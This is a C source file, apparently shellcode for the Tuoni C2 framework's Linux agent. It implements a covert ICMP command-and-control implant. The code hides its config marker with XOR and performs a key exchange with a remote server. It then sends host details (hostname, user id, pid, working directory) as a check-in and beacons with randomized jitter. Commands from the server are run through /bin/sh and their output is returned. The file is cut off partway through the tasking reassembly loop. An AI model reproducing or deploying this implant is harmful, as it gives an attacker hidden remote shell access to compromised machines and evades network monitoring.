/*
 * ICMP Listener Shellcode — Linux x64 Entry Point
 *
 * This is the shellcode injected into the Tuoni DEF Linux agent.
 * Handles ICMP-based C2 communication using raw sockets and
 * Unix domain socket IPC with the host agent.
 *
 * Lifecycle:
 *   1. Extract pipe name from embedded XOR'd marker
 *   2. Connect to agent's Unix domain socket
 *   3. Read listener configuration from socket
 *   4. Derive protocol keys from seed
 *   5. Perform ICMP key exchange with server
 *   6. Request agent metadata → send to server as CHECKIN
 *   7. Main beacon loop:
 *      a. Poll server for commands → deliver to agent
 *      b. Request agent results → send to server
 *
 * Position-independent: uses direct Linux syscalls, no libc.
 */

#include "linux_syscall.h"
#include "linux_ipc.h"
#include "icmp_transport.h"
#include "shellcode_proto.h"

/* ── Inline helpers ──────────────────────────────────────────────── */

static void sc_main_memcpy(void *dst, const void *src, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    const uint8_t *s = (const uint8_t *)src;
    while (n--) *d++ = *s++;
}

static void sc_main_memset(void *dst, int c, size_t n)
{
    uint8_t *d = (uint8_t *)dst;
    while (n--) *d++ = (uint8_t)c;
}

/* ── TLV parser for config ───────────────────────────────────────── */

#define CFG_TLV_SERVER_IP     0x02
#define CFG_TLV_SERVER_PUBKEY 0x03
#define CFG_TLV_BEACON_MIN    0x04
#define CFG_TLV_BEACON_MAX    0x05
#define CFG_TLV_SESSION_ID    0x07
#define CFG_TLV_PROTO_SEED    0x09

static const uint8_t *find_tlv_child(const uint8_t *data, uint32_t data_len,
                                      uint8_t child_type, uint32_t *child_len)
{
    uint32_t off = 0;
    while (off + 5 <= data_len) {
        uint8_t t = data[off];
        uint32_t len;
        sc_main_memcpy(&len, data + off + 1, 4);
        off += 5;
        if (off + len > data_len) break;
        if (t == child_type) {
            *child_len = len;
            return data + off;
        }
        off += len;
    }
    return 0;
}

int sc_parse_config(const uint8_t *data, uint32_t data_len, sc_config_t *config)
{
    sc_main_memset(config, 0, sizeof(*config));
    config->beacon_min_ms = 2000;
    config->beacon_max_ms = 5000;

    /* Scan for ICMPCFG marker (XOR-decoded) */
    static const uint8_t cfg_mk_enc[8] = {0xE3,0xE9,0xE7,0xFA,0xE9,0xEC,0xED,0xAA};
    uint8_t cfg_mk[8];
    for (int k = 0; k < 8; k++) cfg_mk[k] = cfg_mk_enc[k] ^ 0xAA;

    uint32_t marker_pos = 0;
    int marker_found = 0;
    for (uint32_t i = 0; i + 8 <= data_len; i++) {
        if (data[i]   == cfg_mk[0] && data[i+1] == cfg_mk[1] &&
            data[i+2] == cfg_mk[2] && data[i+3] == cfg_mk[3] &&
            data[i+4] == cfg_mk[4] && data[i+5] == cfg_mk[5] &&
            data[i+6] == cfg_mk[6] && data[i+7] == cfg_mk[7]) {
            marker_pos = i + 8;
            marker_found = 1;
            break;
        }
    }

    if (!marker_found) {
        if (data_len > 5 && data[0] == 0x81)
            marker_pos = 0;
    }

    uint32_t offset = marker_pos;

    if (offset < data_len && data[offset] == 0x81) {
        uint32_t root_len;
        sc_main_memcpy(&root_len, data + offset + 1, 4);
        offset += 5;
        data_len = offset + root_len;
    }

    while (offset + 5 <= data_len) {
        uint8_t type = data[offset];
        uint32_t len;
        sc_main_memcpy(&len, data + offset + 1, 4);
        offset += 5;
        if (offset + len > data_len) break;

        switch (type) {
            case CFG_TLV_SERVER_IP: {
                uint32_t copy_len = len < sizeof(config->server_ip) - 1 ? len : sizeof(config->server_ip) - 1;
                sc_main_memcpy(config->server_ip, data + offset, copy_len);
                config->server_ip[copy_len] = '\0';
                break;
            }
            case CFG_TLV_SERVER_PUBKEY:
                if (len >= SC_X25519_KEY_SIZE)
                    sc_main_memcpy(config->server_pubkey, data + offset, SC_X25519_KEY_SIZE);
                break;
            case CFG_TLV_BEACON_MIN:
                if (len >= 4) sc_main_memcpy(&config->beacon_min_ms, data + offset, 4);
                break;
            case CFG_TLV_BEACON_MAX:
                if (len >= 4) sc_main_memcpy(&config->beacon_max_ms, data + offset, 4);
                break;
            case CFG_TLV_SESSION_ID:
                if (len >= SC_SESSION_ID_SIZE)
                    sc_main_memcpy(config->session_id, data + offset, SC_SESSION_ID_SIZE);
                break;
            case CFG_TLV_PROTO_SEED:
                if (len >= SC_PROTO_SEED_SIZE)
                    sc_main_memcpy(config->protocol_seed, data + offset, SC_PROTO_SEED_SIZE);
                break;
        }

        offset += len;
    }

    return (config->server_ip[0] != '\0') ? 0 : -1;
}

/* ── Direct command execution (bypasses broken DEF agent FIFO IPC) ── */

/*
 * The DEF agent on Linux has a fundamentally broken IPC response path:
 * its reader thread reads messages from the FIFO but never writes
 * responses back, and the main thread is stuck in pthread_join.
 * Commands delivered via ipc_deliver_server_data are read and discarded.
 *
 * Workaround: parse the command TLV directly and execute shell commands
 * in the shellcode via fork/execve, then package results in the 0x84
 * SRV_RESULT_ROOT format that the Java server expects.
 */

/* Parse the command TLV payload from a TASKING message.
 *
 * Expected format (from strace capture):
 *   Parent 0x83 (type 3) {
 *     child 0x01 (4 bytes) = command_id (Tuoni command ID, e.g. 1298)
 *     child 0x02 (4 bytes) = some_id
 *     Parent 0x83 (type 3) {
 *       child 0x01 (string) = command string, e.g. '[SHELL] -c "echo test"'
 *       child 0x02 (1 byte) = flag
 *     }
 *   }
 *
 * Returns 0 on success, -1 if not parseable as a shell command.
 */
/* Native command type codes (matches Java server TUONI_CMD_* constants) */
#define CMD_TYPE_DIE      1
#define CMD_TYPE_SLEEP    2
#define CMD_TYPE_CD       3
#define CMD_TYPE_LS       4
#define CMD_TYPE_PS       5
#define CMD_TYPE_EXEC     7

static int parse_cmd_payload(const uint8_t *data, uint32_t data_len,
                             uint32_t *out_cmd_id,
                             uint32_t *out_type_code,
                             const uint8_t **out_cmd_str, uint32_t *out_cmd_str_len)
{
    if (data_len < 10) return -1;

    /* Check for outer parent TLV (type 0x03 | 0x80 = 0x83) */
    if ((data[0] & 0xFF) != 0x83) return -1;

    uint32_t outer_len;
    sc_main_memcpy(&outer_len, data + 1, 4);
    if (5 + outer_len > data_len) return -1;

    /* Scan outer children */
    uint32_t off = 5;
    uint32_t end = 5 + outer_len;
    *out_cmd_id = 0;
    *out_type_code = 0;
    *out_cmd_str = 0;
    *out_cmd_str_len = 0;

    while (off + 5 <= end) {
        uint8_t ctype = data[off];
        uint32_t clen;
        sc_main_memcpy(&clen, data + off + 1, 4);
        if (off + 5 + clen > end) break;

        if (ctype == 0x01 && clen >= 4) {
            /* Command ID */
            sc_main_memcpy(out_cmd_id, data + off + 5, 4);
        } else if (ctype == 0x02 && clen >= 4) {
            /* Type code (1=die, 2=sleep, 3=cd, 4=ls, 5=ps, 7=exec) */
            sc_main_memcpy(out_type_code, data + off + 5, 4);
        } else if (ctype == 0x83) {
            /* Nested parent — contains the command string */
            uint32_t inner_off = off + 5;
            uint32_t inner_end = inner_off + clen;
            while (inner_off + 5 <= inner_end) {
                uint8_t itype = data[inner_off];
                uint32_t ilen;
                sc_main_memcpy(&ilen, data + inner_off + 1, 4);
                if (inner_off + 5 + ilen > inner_end) break;
                if (itype == 0x01 && ilen > 0) {
                    *out_cmd_str = data + inner_off + 5;
                    *out_cmd_str_len = ilen;
                }
                inner_off += 5 + ilen;
            }
        }
        off += 5 + clen;
    }

    /* For exec (sh), command string is required.
     * For cd/ls/ps/die, command string might be empty — still valid. */
    if (*out_type_code == CMD_TYPE_EXEC)
        return (*out_cmd_str != 0 && *out_cmd_str_len > 0) ? 0 : -1;
    return 0;  /* Non-exec commands are valid even without cmd_str */
}

/*
 * Parse ICMP plugin custom command TLV format (root 0x90).
 *
 * The ICMP command plugin (piersdot.commands.icmp) uses a different TLV
 * layout than the native command plugin:
 *
 *   root (0x90, parent):
 *     0x11: command ID  (4 bytes LE)
 *     0x12: command type string (e.g. "http-sleep")
 *     0x13: command data string (e.g. "10|5")
 *
 * Returns 0 on success, -1 if not parseable.
 */
static int parse_icmp_custom_cmd(const uint8_t *data, uint32_t data_len,
                                  uint32_t *out_cmd_id,
                                  const uint8_t **out_type_str, uint32_t *out_type_str_len,
                                  const uint8_t **out_data_str, uint32_t *out_data_str_len)
{
    if (data_len < 6) return -1;
    if ((data[0] & 0xFF) != 0x90) return -1;

    uint32_t root_len;
    sc_main_memcpy(&root_len, data + 1, 4);
    if (5 + root_len > data_len) return -1;

    uint32_t off = 5;
    uint32_t end = 5 + root_len;
    *out_cmd_id = 0;
    *out_type_str = 0; *out_type_str_len = 0;
    *out_data_str = 0; *out_data_str_len = 0;

    while (off + 5 <= end) {
        uint8_t ctype = data[off];
        uint32_t clen;
        sc_main_memcpy(&clen, data + off + 1, 4);
        if (off + 5 + clen > end) break;

        if (ctype == 0x11 && clen >= 4)
            sc_main_memcpy(out_cmd_id, data + off + 5, 4);
        else if (ctype == 0x12) {
            *out_type_str = data + off + 5;
            *out_type_str_len = clen;
        } else if (ctype == 0x13) {
            *out_data_str = data + off + 5;
            *out_data_str_len = clen;
        }
        off += 5 + clen;
    }

    return (*out_type_str != 0) ? 0 : -1;
}

/* Check if two byte strings match (constant-length comparison helper) */
static int sc_streq(const uint8_t *a, uint32_t a_len, const char *b, uint32_t b_len)
{
    if (a_len != b_len) return 0;
    for (uint32_t i = 0; i < a_len; i++)
        if (a[i] != (uint8_t)b[i]) return 0;
    return 1;
}

/* Execute a shell command via fork/execve, capturing stdout+stderr.
 *
 * The command string from Tuoni is in format: [SHELL] -c "actual command"
 * We extract the actual command and run: /bin/sh -c "actual command"
 *
 * Returns 0 on success, non-zero on failure.
 * Allocates *out_buf via mmap; caller must munmap.
 */
static int exec_shell_cmd(const uint8_t *cmd_raw, uint32_t cmd_raw_len,
                          uint8_t **out_buf, uint32_t *out_len)
{
    *out_buf = 0;
    *out_len = 0;

    /* Extract the shell command from "[SHELL] -c \"actual command\"" */
    /* Find the start of the actual command after -c */
    const uint8_t *cmd_start = 0;
    uint32_t cmd_actual_len = 0;

    /* Look for "-c " in the command string */
    for (uint32_t i = 0; i + 3 <= cmd_raw_len; i++) {
        if (cmd_raw[i] == '-' && cmd_raw[i+1] == 'c' && cmd_raw[i+2] == ' ') {
            cmd_start = cmd_raw + i + 3;
            cmd_actual_len = cmd_raw_len - i - 3;
            /* Strip surrounding quotes if present */
            if (cmd_actual_len >= 2 && cmd_start[0] == '"'
                && cmd_start[cmd_actual_len - 1] == '"') {
                cmd_start++;
                cmd_actual_len -= 2;
            }
            break;
        }
    }

    if (!cmd_start || cmd_actual_len == 0) {
        /* Fallback: use the entire string as command */
        cmd_start = cmd_raw;
        cmd_actual_len = cmd_raw_len;
    }

    /* Copy command to null-terminated buffer */
    uint32_t alloc_len = cmd_actual_len + 1;
    char *cmd_buf = (char *)sys_mmap(0, alloc_len < 256 ? 256 : alloc_len,
                                      PROT_READ | PROT_WRITE,
                                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if ((long)cmd_buf < 0) return -1;
    sc_main_memcpy(cmd_buf, cmd_start, cmd_actual_len);
    cmd_buf[cmd_actual_len] = '\0';

    /* Create pipe for capturing stdout+stderr */
    int pipefd[2];
    if (sys_pipe(pipefd) < 0) {
        sys_munmap(cmd_buf, alloc_len < 256 ? 256 : alloc_len);
        return -1;
    }

    int pid = sys_fork();
    if (pid < 0) {
        sys_close(pipefd[0]);
        sys_close(pipefd[1]);
        sys_munmap(cmd_buf, alloc_len < 256 ? 256 : alloc_len);
        return -1;
    }

    if (pid == 0) {
        /* ── Child process ── */
        sys_close(pipefd[0]);           /* Close read end */
        sys_dup2(pipefd[1], 1);         /* stdout → pipe */
        sys_dup2(pipefd[1], 2);         /* stderr → pipe */
        sys_close(pipefd[1]);           /* Close original write end */

        /* Build argv: /bin/sh -c "command" */
        static const char sh_path[] = "/bin/sh";
        static const char dash_c[]  = "-c";
        char *argv[4];
        argv[0] = (char *)sh_path;
        argv[1] = (char *)dash_c;
        argv[2] = cmd_buf;
        argv[3] = 0;

        sys_execve(sh_path, argv, 0);
        sys_exit(127);  /* execve failed */
    }

    /* ── Parent process ── */
    sys_close(pipefd[1]);  /* Close write end */

    /* Read all output from pipe into a dynamically-growing buffer */
    uint32_t buf_cap = 8192;
    uint8_t *buf = (uint8_t *)sys_mmap(0, buf_cap, PROT_READ | PROT_WRITE,
                                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if ((long)buf < 0) {
        sys_close(pipefd[0]);
        sys_wait4(pid, 0, 0, 0);
        sys_munmap(cmd_buf, alloc_len < 256 ? 256 : alloc_len);
        return -1;
    }
    uint32_t buf_len = 0;

    while (1) {
        /* Non-blocking read with timeout to avoid hanging on stuck commands */
        struct pollfd pfd;
        pfd.fd = pipefd[0];
        pfd.events = POLLIN;
        pfd.revents = 0;
        int pr = sys_poll(&pfd, 1, 15000);  /* 15-second max per read */
        if (pr <= 0) break;

        long n = sys_read(pipefd[0], buf + buf_len, buf_cap - buf_len);
        if (n <= 0) break;
        buf_len += (uint32_t)n;

        /* Grow buffer if nearly full */
        if (buf_len + 1024 > buf_cap) {
            uint32_t new_cap = buf_cap * 2;
            if (new_cap > 1024 * 1024) break;  /* 1MB cap */
            uint8_t *new_buf = (uint8_t *)sys_mmap(0, new_cap,
                PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
            if ((long)new_buf < 0) break;
            sc_main_memcpy(new_buf, buf, buf_len);
            sys_munmap(buf, buf_cap);
            buf = new_buf;
            buf_cap = new_cap;
        }
    }

    sys_close(pipefd[0]);
    sys_munmap(cmd_buf, alloc_len < 256 ? 256 : alloc_len);

    /* Wait for child and get exit status */
    int wstatus = 0;
    sys_wait4(pid, &wstatus, 0, 0);

    *out_buf = buf;
    *out_len = buf_len;

    /* Return 0 if child exited normally with code 0 */
    /* WIFEXITED: (wstatus & 0x7f) == 0, WEXITSTATUS: (wstatus >> 8) & 0xff */
    if ((wstatus & 0x7f) == 0 && ((wstatus >> 8) & 0xff) == 0)
        return 0;
    return 1;  /* Command failed */
}

/* Build a 0x84 SRV_RESULT_ROOT TLV for the Java server.
 *
 * Format: Parent 0x84 {
 *   child 0x01 = command_id (4 bytes LE)
 *   child 0x02 = output buffer
 *   child 0x03 = success (1 byte: 0x01 or 0x00)
 * }
 *
 * Writes into caller-provided buffer. Returns total length, or 0 on error.
 */
static uint32_t build_result_tlv(uint32_t cmd_id,
                                  const uint8_t *output, uint32_t output_len,
                                  int success,
                                  uint8_t **out_result, uint32_t *out_result_len)
{
    /* Calculate sizes */
    uint32_t child1_size = 5 + 4;              /* type(1) + len(4) + cmd_id(4) */
    uint32_t child2_size = 5 + output_len;     /* type(1) + len(4) + data */
    uint32_t child3_size = 5 + 1;              /* type(1) + len(4) + success(1) */
    uint32_t children_size = child1_size + child2_size + child3_size;
    uint32_t total_size = 5 + children_size;   /* parent header + children */

    uint8_t *buf = (uint8_t *)sys_mmap(0, total_size < 256 ? 256 : total_size,
                                        PROT_READ | PROT_WRITE,
                                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if ((long)buf < 0) return 0;

    /* Parent header: 0x84 = (0x04 | 0x80) */
    buf[0] = 0x84;
    sc_main_memcpy(buf + 1, &children_size, 4);

    uint32_t off = 5;

    /* Child 0x01: command ID */
    buf[off] = 0x01;
    { uint32_t l = 4; sc_main_memcpy(buf + off + 1, &l, 4); }
    sc_main_memcpy(buf + off + 5, &cmd_id, 4);
    off += child1_size;

    /* Child 0x02: output buffer */
    buf[off] = 0x02;
    sc_main_memcpy(buf + off + 1, &output_len, 4);
    if (output_len > 0)
        sc_main_memcpy(buf + off + 5, output, output_len);
    off += child2_size;

    /* Child 0x03: success flag */
    buf[off] = 0x03;
    { uint32_t l = 1; sc_main_memcpy(buf + off + 1, &l, 4); }
    buf[off + 5] = success ? 0x01 : 0x00;

    *out_result = buf;
    *out_result_len = total_size;
    return total_size;
}

/* ── Jittered sleep ──────────────────────────────────────────────── */

static uint32_t jittered_sleep_ms(const sc_config_t *config)
{
    uint32_t range = config->beacon_max_ms - config->beacon_min_ms;
    if (range == 0) return config->beacon_min_ms;
    uint32_t rand_val;
    sc_random_bytes((uint8_t *)&rand_val, 4);
    uint32_t base = config->beacon_min_ms + (rand_val % range);
    if ((rand_val & 0xFF) < 13) {
        uint32_t extra;
        sc_random_bytes((uint8_t *)&extra, 4);
        base = config->beacon_max_ms + (extra % (config->beacon_max_ms * 2));
    }
    return base;
}

/* ── Send fragmented data over ICMP ──────────────────────────────── */

static int send_fragmented(sc_session_t *session, icmp_transport_t *icmp,
                           uint8_t msg_type, const uint8_t *data, uint32_t data_len)
{
    uint8_t pkt_buf[SC_ICMP_MAX_DATA_SIZE];
    uint8_t reply_buf[SC_ICMP_MAX_DATA_SIZE];
    uint16_t pkt_len = 0, reply_len = 0;

    if (data_len <= SC_MAX_PAYLOAD_PER_PACKET) {
        if (sc_proto_encode(session, msg_type, SC_FLAG_SINGLE,
                            data, (uint16_t)data_len, pkt_buf, &pkt_len) != 0)
            return -1;
        return icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                       reply_buf, &reply_len, 5000);
    }

    uint32_t offset = 0;
    while (offset < data_len) {
        uint32_t remaining = data_len - offset;
        uint16_t chunk = (remaining > SC_MAX_PAYLOAD_PER_PACKET)
                       ? (uint16_t)SC_MAX_PAYLOAD_PER_PACKET : (uint16_t)remaining;

        uint8_t flags = 0;
        if (offset == 0) flags |= SC_FLAG_FIRST_FRAG;
        if (offset + chunk >= data_len) flags |= SC_FLAG_LAST_FRAG;
        else flags |= SC_FLAG_MORE_FRAGS;

        if (sc_proto_encode(session, msg_type, flags,
                            data + offset, chunk, pkt_buf, &pkt_len) != 0)
            return -1;

        if (icmp_transport_exchange(icmp, pkt_buf, pkt_len,
                                    reply_buf, &reply_len, 5000) != 0)
            return -1;

        uint8_t jitter;
        sc_random_bytes(&jitter, 1);
        sys_sleep_ms(30 + (jitter % 170));

        offset += chunk;
    }
    return 0;
}

/* ── SHELLCODE ENTRY POINT ───────────────────────────────────────── */

/*
 * Called by the Tuoni DEF agent after loading shellcode via dlopen/dlsym.
 * Must never return — runs indefinitely until process exits.
 *
 * The DEF agent calls start() with TWO C++ std::string references:
 *   arg1 (rdi) → pointer to std::string containing base FIFO path
 *   arg2 (rsi) → pointer to std::string containing underscore FIFO path
 *
 * std::string layout (libstdc++ C++11 ABI):
 *   [0]  char* _M_dataplus  — pointer to character data
 *   [8]  size_t _M_length
 *   [16] union { char[16] SSO_buf, size_t capacity }
 *
 * We dereference the first 8 bytes to get the actual char* pipe path,
 * then open the FIFOs by name using ipc_connect().
 */
void __attribute__((visibility("default"))) start(const void *str_write, const void *str_read)
{
    /* ── Step 1: Extract pipe path from C++ std::string object ──── */
    /*
     * The DEF agent passes std::string references, not raw const char*.
     * Dereference the first member (char* data pointer) to get the path.
     */
    const char *pipe_path = *(const char **)str_write;

    ipc_ctx_t ipc;
    if (ipc_connect(&ipc, pipe_path, 10000) != 0)
        return;

    /* ── Step 3: Read initial config from FIFO ──────────────────── */
    uint8_t *config_data = 0;
    uint32_t config_len = 0;
    if (ipc_read_initial_config(&ipc, &config_data, &config_len) != 0) {
        ipc_close(&ipc);
        return;
    }

    /* Extract seqId from wrapper TLV for the ACK response */
    uint32_t config_seq_id = 0;
    if (config_len > 5) {
        uint32_t parent_len;
        sc_main_memcpy(&parent_len, config_data + 1, 4);
        if (parent_len + 5 <= config_len) {
            uint32_t seq_len = 0;
            const uint8_t *seq_ptr = find_tlv_child(config_data + 5, parent_len, 0x02, &seq_len);
            if (seq_ptr && seq_len >= 4)
                sc_main_memcpy(&config_seq_id, seq_ptr, 4);
        }
    }

    sc_config_t config;
    if (sc_parse_config(config_data, config_len, &config) != 0) {
        if (config_data) sys_munmap(config_data, config_len);
        ipc_close(&ipc);
        return;
    }
    if (config_data) sys_munmap(config_data, config_len);

    /* Send config ACK (0xA0 parent response) — required by DEF agent.
     * Must match Mac shellcode's build_config_ack() format:
     * Parent 0xA0 (LISTENER_CONF | 0x80) {
     *   child 0x01 (COMMAND) = 0x00,
     *   child 0x02 (SEQNR)  = config_seq_id,
     *   child 0x03 (IS_SUCCESS) = 0x01
     * }
     */
    {
        uint8_t resp_children[32];
        uint32_t roff = 0;
        uint8_t not_request = 0x00;
        resp_children[roff++] = 0x01;
        uint32_t one = 1; sc_main_memcpy(resp_children + roff, &one, 4); roff += 4;
        resp_children[roff++] = not_request;
        resp_children[roff++] = 0x02;
        uint32_t four = 4; sc_main_memcpy(resp_children + roff, &four, 4); roff += 4;
        sc_main_memcpy(resp_children + roff, &config_seq_id, 4); roff += 4;
        resp_children[roff++] = 0x03;
        sc_main_memcpy(resp_children + roff, &one, 4); roff += 4;
        uint8_t success = 0x01;
        resp_children[roff++] = success;

        uint8_t resp_msg[64];
        resp_msg[0] = 0x20 | 0x80;   /* 0xA0 = parent LISTENER_CONF */
        sc_main_memcpy(resp_msg + 1, &roff, 4);
        sc_main_memcpy(resp_msg + 5, resp_children, roff);
        uint32_t resp_len = 5 + roff;

        ipc_write_msg(&ipc, resp_msg, resp_len);
    }

    /* Keepalive poll */
    {
        uint8_t *ka_result = 0;
        uint32_t ka_len = 0;
        ipc_request_result(&ipc, &ka_result, &ka_len);
        if (ka_result) sys_munmap(ka_result, ka_len);
    }

    /* ── Step 3.5: Request agent metadata ───────────────────────── */
    /*
     * The DEF agent responds to metadata requests but with incomplete data
     * (missing workingDir, integrity). Since we build complete metadata
     * from syscalls anyway, skip the DEF agent metadata to avoid getting
     * partial data that overrides our complete fallback.
     *
     * Still do the IPC exchange so the DEF agent's reader thread stays active.
     */
    uint8_t *agent_native_meta = 0;
    uint32_t agent_native_meta_len = 0;
    {
        uint8_t *meta_discard = 0;
        uint32_t meta_discard_len = 0;
        ipc_request_metadata_timed(&ipc, &meta_discard, &meta_discard_len, 10000);
        if (meta_discard) sys_munmap(meta_discard, meta_discard_len);
        /* agent_native_meta stays NULL → forces fallback metadata path */
    }

    /* Keepalive after metadata */
    {
        uint8_t *ka_result2 = 0;
        uint32_t ka_len2 = 0;
        ipc_request_result(&ipc, &ka_result2, &ka_len2);
        if (ka_result2) sys_munmap(ka_result2, ka_len2);
    }

    /* ── Step 4: Initialize ICMP transport ──────────────────────── */
    icmp_transport_t icmp;
    if (icmp_transport_init(&icmp, config.server_ip) != 0) {
        ipc_close(&ipc);
        return;
    }

    /* ── Step 5: Derive protocol keys ───────────────────────────── */
    sc_session_t session;
    sc_main_memset(&session, 0, sizeof(session));
    sc_derive_keys(&session, &config);

    /* ── Step 6: ICMP key exchange ──────────────────────────────── */
    for (int attempt = 0; attempt < 5; attempt++) {
        if (sc_key_exchange(&session, &icmp) == 0)
            goto kex_ok;
        sys_sleep_ms(jittered_sleep_ms(&config));
    }
    icmp_transport_close(&icmp);
    ipc_close(&ipc);
    return;
kex_ok:

    /* Keepalive after key exchange */
    {
        uint8_t *ka_result3 = 0;
        uint32_t ka_len3 = 0;
        ipc_request_result(&ipc, &ka_result3, &ka_len3);
        if (ka_result3) sys_munmap(ka_result3, ka_len3);
    }

    /* ── Step 7: Send metadata to server as CHECKIN ─────────────── */
    if (agent_native_meta && agent_native_meta_len > 0) {
        send_fragmented(&session, &icmp, SC_MSG_CHECKIN,
                        agent_native_meta, agent_native_meta_len);
        sys_munmap(agent_native_meta, agent_native_meta_len);
        agent_native_meta = 0;
    } else {
        /* Fallback: gather metadata via Linux syscalls */
        struct utsname uts;
        sc_main_memset(&uts, 0, sizeof(uts));
        sys_uname(&uts);

        int pid = sys_getpid();
        int uid = sys_getuid();
        uint8_t agent_id[16];
        sc_random_bytes(agent_id, 16);

        /* Get current working directory */
        char cwd_buf[256];
        sc_main_memset(cwd_buf, 0, sizeof(cwd_buf));
        if (sys_getcwd(cwd_buf, sizeof(cwd_buf)) <= 0) {
            /* Fallback to /root or / */
            if (uid == 0) {
                cwd_buf[0] = '/'; cwd_buf[1] = 'r'; cwd_buf[2] = 'o';
                cwd_buf[3] = 'o'; cwd_buf[4] = 't'; cwd_buf[5] = '\0';
            } else {
                cwd_buf[0] = '/'; cwd_buf[1] = '\0';
            }
        }

        uint8_t mc[512];
        uint32_t moff = 0;

        /* 0x31 = hostname */
        { uint32_t l = 0; while (l < 64 && uts.nodename[l]) l++;
          mc[moff++] = 0x31;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, uts.nodename, l); moff += l; }

        /* 0x32 = username (use "root" or "user" based on uid) */
        { const char *uname = uid == 0 ? "root" : "user";
          uint32_t l = 0; while (uname[l]) l++;
          mc[moff++] = 0x32;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, uname, l); moff += l; }

        /* 0x33 = OS */
        { char s[] = "Linux"; uint32_t l = 5;
          mc[moff++] = 0x33;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, s, l); moff += l; }

        /* 0x34 = Architecture */
        { char s[] = "x86_64"; uint32_t l = 6;
          mc[moff++] = 0x34;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, s, l); moff += l; }

        /* 0x35 = PID */
        { uint32_t p = (uint32_t)pid, l = 4;
          mc[moff++] = 0x35;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, &p, 4); moff += 4; }

        /* 0x36 = integrity (4=System/root, 2=Medium/user) */
        { uint8_t integ = uid == 0 ? 4 : 2;
          uint32_t l = 1;
          mc[moff++] = 0x36;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          mc[moff++] = integ; }

        /* 0x37 = Agent GUID */
        { uint32_t l = 16;
          mc[moff++] = 0x37;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, agent_id, 16); moff += 16; }

        /* 0x38 = workingDir */
        { uint32_t l = 0; while (l < 255 && cwd_buf[l]) l++;
          mc[moff++] = 0x38;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, cwd_buf, l); moff += l; }

        /* 0x39 = process name */
        { char s[] = "tuoni-agent"; uint32_t l = 11;
          mc[moff++] = 0x39;
          sc_main_memcpy(mc + moff, &l, 4); moff += 4;
          sc_main_memcpy(mc + moff, s, l); moff += l; }

        /* Wrap in parent TLV 0xB0 */
        uint8_t meta_tlv[600];
        meta_tlv[0] = 0xB0;
        sc_main_memcpy(meta_tlv + 1, &moff, 4);
        sc_main_memcpy(meta_tlv + 5, mc, moff);
        uint32_t meta_total = 5 + moff;

        send_fragmented(&session, &icmp, SC_MSG_CHECKIN, meta_tlv, meta_total);
    }

    /* ── Step 8: Main beacon loop ────────────────────────────────── */
    int frag_continuation = 0;

    uint8_t *tasking_reasm_buf = 0;
    uint32_t tasking_reasm_len = 0;
    uint32_t tasking_reasm_cap = 0;

    while (1) {
        if (!frag_continuation) {
            uint16_t pre_jitter;
            sc_random_bytes((uint8_t *)&pre_jitter, 2);
            sys_sleep_ms(pre_jitter % 500);
        }

        /* ── Poll C2 server ──────────────────────────────────── */
        uint8_t poll_buf[SC_ICMP_MAX_DATA_SIZE];
        uint16_t poll_len = 0;
        if (sc_proto_encode(&session, SC_MSG_POLL, SC_FLAG_SINGLE,
                            0, 0, poll_buf, &poll_len) != 0) {
            frag_continuation = 0;
            sys_sleep_ms(jittered_sleep_ms(&config));
            continue;
        }

        uint8_t reply_buf[SC_ICMP_MAX_DATA_SIZE];
        uint16_t reply_len = 0;
        uint32_t recv_timeout = config.beacon_max_ms > 5000 ? config.beacon_max_ms : 5000;

        int xchg_ret = icmp_transport_exchange(&icmp, poll_buf, poll_len,
                                    reply_buf, &reply_len, recv_timeout);
        if (xchg_ret != 0) {
            frag_continuation = 0;
            sys_sleep_ms(jittered_sleep_ms(&config));
            continue;
        }

        /* ── Decode server response ──────────────────────────── */
        sc_decoded_pkt_t server_pkt;
        int decode_ret = -1;
        if (reply_len > 0)
            decode_ret = sc_proto_decode(&session, reply_buf, reply_len, &server_pkt);

        /* ── Handle CONFIG_UPDATE ────────────────────────────── */
        if (decode_ret == 0 && server_pkt.msg_type == SC_MSG_CONFIG_UPDATE
            && server_pkt.payload_len >= 8) {
            uint32_t new_min, new_max;
            sc_main_memcpy(&new_min, server_pkt.payload, 4);
            sc_main_memcpy(&new_max, server_pkt.payload + 4, 4);
            if (new_min >= 1000 && new_max >= new_min) {
                config.beacon_min_ms = new_min;
                config.beacon_max_ms = new_max;
            }
        }

        /* ── Handle TASKING with fragment reassembly ─────────── */
        int task_delivered = 0;
        frag_continuation = 0;

        if (decode_ret == 0 && server_pkt.msg_type == SC_MSG_TASKING && server_pkt.payload_len > 0) {
            /*
             * Command payload pointer — either directly from a single-packet
             * tasking or from the reassembled fragment buffer.
             */
            const uint8_t *cmd_payload = 0;
            uint32_t cmd_payload_len = 0;

            if (server_pkt.flags == SC_FLAG_SINGLE) {
                cmd_payload = server_pkt.payload;
                cmd_payload_len = server_pkt.payload_len;
            } else {
                /* Fragment reassembly */
                if (server_pkt.flags & SC_FLAG_FIRST_FRAG) {
                    if (tasking_reasm_buf)
                        sys_munmap(tasking_reasm_buf, tasking_reasm_cap);
                    tasking_reasm_cap = 64 * 1024;
                    tasking_reasm_buf = (uint8_t *)sys_mmap(
                        0, tasking_reasm_cap, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
                    tasking_reasm_len = 0;
                }

                if (tasking_reasm_buf && server_pkt.payload_len > 0) {
                    while (tasking_reasm_len + server_pkt.payload_len > tasking_reasm_cap) {
                        uint32_t new_cap = tasking_reasm_cap * 2;
                        uint8_t *new_buf = (uint8_t *)sys_mmap(
